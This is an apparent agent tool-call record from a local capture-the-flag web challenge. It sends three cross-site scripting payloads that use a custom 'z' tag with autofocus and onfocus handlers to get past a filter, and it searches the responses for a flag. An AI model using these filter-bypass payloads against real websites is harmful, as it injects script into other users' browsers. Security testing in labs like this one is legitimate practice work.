# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"keyword":"flag","max-requests":3,"query":{"name":"{{params(payload)}}"},"timeout":30,"url":"http://127.0.0.1:32925/page","variables":{"payload":["\u003cz autofocus onfocus=\"alert('XSS')\"\u003e","\u003cz onfocus=\"alert('XSS')\" autofocus\u003e","\u003cz autofocus onfocus=alert(/XSS/)\u003e"]}},"identifier":"xss_z_tag_bypass"}
```

